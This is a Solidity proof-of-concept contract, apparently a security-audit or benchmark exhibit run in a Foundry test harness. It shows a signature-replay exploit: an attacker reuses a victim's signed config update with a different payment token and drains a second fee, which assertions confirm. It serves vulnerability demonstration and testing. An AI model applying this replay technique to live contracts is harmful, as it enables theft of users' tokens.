// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_456_L10_r1 is ExhibitHarness {
    MockERC20 internal tokenB;
    address internal victim;
    address internal attacker;
    uint256 internal constant VICTIM_PK = 0xA11CE;
    uint256 internal constant FEE = 100e18;
    string internal constant SERVER = "app.crestal.network";
    string internal constant CONFIG = "updated-config";

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        victim = vm.addr(VICTIM_PK);
        attacker = address(0xBEEF);
        tokenB = new MockERC20();

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(tokenB));

        _configure();
        (bytes32 requestID, bytes32 pid) = _createDeployment();
        bytes memory sig = _sign(pid);

        // Victim legitimately uses the signature with mockToken (the token they intended).
        vm.prank(victim);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, requestID, CONFIG, sig);

        uint256 beforeB = tokenB.balanceOf(victim);

        // Attacker replays the exact same signature but substitutes tokenB.
        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(address(tokenB), pid, requestID, CONFIG, sig);

        uint256 afterB = tokenB.balanceOf(victim);
        assertEq(beforeB - afterB, FEE, "replay did not drain tokenB");
        assertEq(tokenB.balanceOf(blueprint.feeCollectionWalletAddress()), FEE, "fee not collected in tokenB");
    }

    function _configure() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.addPaymentAddress(address(tokenB));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), FEE);
        blueprint.setUpdateCreateAgentTokenCost(address(tokenB), FEE);

        mockToken.mint(victim, 1000e18);
        tokenB.mint(victim, 1000e18);

        vm.startPrank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
        tokenB.approve(address(blueprint), type(uint256).max);
        vm.stopPrank();
    }

    function _createDeployment() private returns (bytes32 requestID, bytes32 pid) {
        pid = projectId;
        vm.prank(victim);
        requestID = blueprint.createAgentWithToken(pid, "proposal", address(0), "server", address(mockToken));
        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(pid, requestID);
    }

    function _sign(bytes32 pid) private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, CONFIG, SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        return abi.encodePacked(r, s, v);
    }
}
